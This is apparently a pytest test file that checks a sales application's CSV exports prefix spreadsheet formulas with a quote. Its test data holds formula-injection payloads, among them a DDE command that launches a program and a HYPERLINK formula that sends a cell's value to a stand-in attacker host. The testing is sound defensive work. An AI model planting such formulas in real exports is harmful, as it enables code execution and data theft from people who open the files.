"""CSV exports neutralise spreadsheet formulas (D8)."""
import csv
import io
from datetime import datetime
from types import SimpleNamespace
from unittest.mock import AsyncMock, MagicMock
from uuid import uuid4

import pytest

from app.services.csv_safety import neutralize_csv_cell, neutralize_csv_row


@pytest.mark.parametrize("raw", ['=HYPERLINK("http://x","y")', "+cmd|' /C calc'!A0", "-2+3", "@SUM(A1:A2)", "\t=1", "\r=1"])
def test_formula_cells_are_prefixed(raw):
    assert neutralize_csv_cell(raw) == "'" + raw


@pytest.mark.parametrize("raw", ["Jane", "acme.com", " =not a formula", "", None, 42, 3.5])
def test_other_cells_are_untouched(raw):
    assert neutralize_csv_cell(raw) == raw


def test_row_helper_keeps_keys():
    assert neutralize_csv_row({"a": "=1", "b": "ok"}) == {"a": "'=1", "b": "ok"}


async def test_prospect_export_neutralises_cells(monkeypatch):
    from app.api.v1.endpoints import contacts

    item = SimpleNamespace(
        first_name='=HYPERLINK("https://evil.example/?"&A2,"x")', last_name="Doe", email="j@acme.com",
        phone="+1 415 555 0100", title="@VP", company_name="Acme", linkedin_url=None, persona=None,
        timezone=None, call_disposition=None, linkedin_status=None, sequence_status=None,
        call_attempt_count=3, assigned_to_name=None, sdr_name=None, created_at=datetime(2026, 1, 1),
    )
    monkeypatch.setattr(contacts, "can_view_all_prospects", AsyncMock(return_value=True))
    monkeypatch.setattr(contacts.ContactRepository, "list_with_company_name", AsyncMock(return_value=([item], 1)))
    filters = SimpleNamespace(as_repo_kwargs=lambda: {})

    session = SimpleNamespace(add=MagicMock(), commit=AsyncMock())
    response = await contacts.export_contacts_csv(session, SimpleNamespace(id=uuid4(), role="admin", is_admin=True), filters)
    (entry,), _ = session.add.call_args
    assert entry.action == "export"  # every export is logged
    body = "".join([chunk async for chunk in response.body_iterator])
    rows = list(csv.reader(io.StringIO(body)))

    assert rows[1][0].startswith("'=HYPERLINK")
    assert rows[1][3] == "'+1 415 555 0100"
    assert rows[1][4] == "'@VP"
    assert rows[1][1] == "Doe"


def test_account_export_rows_are_neutralised():
    from app.api.v1.endpoints import account_sourcing

    rows = account_sourcing._csv_safe_rows([{"name": "=1+1", "domain": "acme.com"}])
    assert rows == [{"name": "'=1+1", "domain": "acme.com"}]
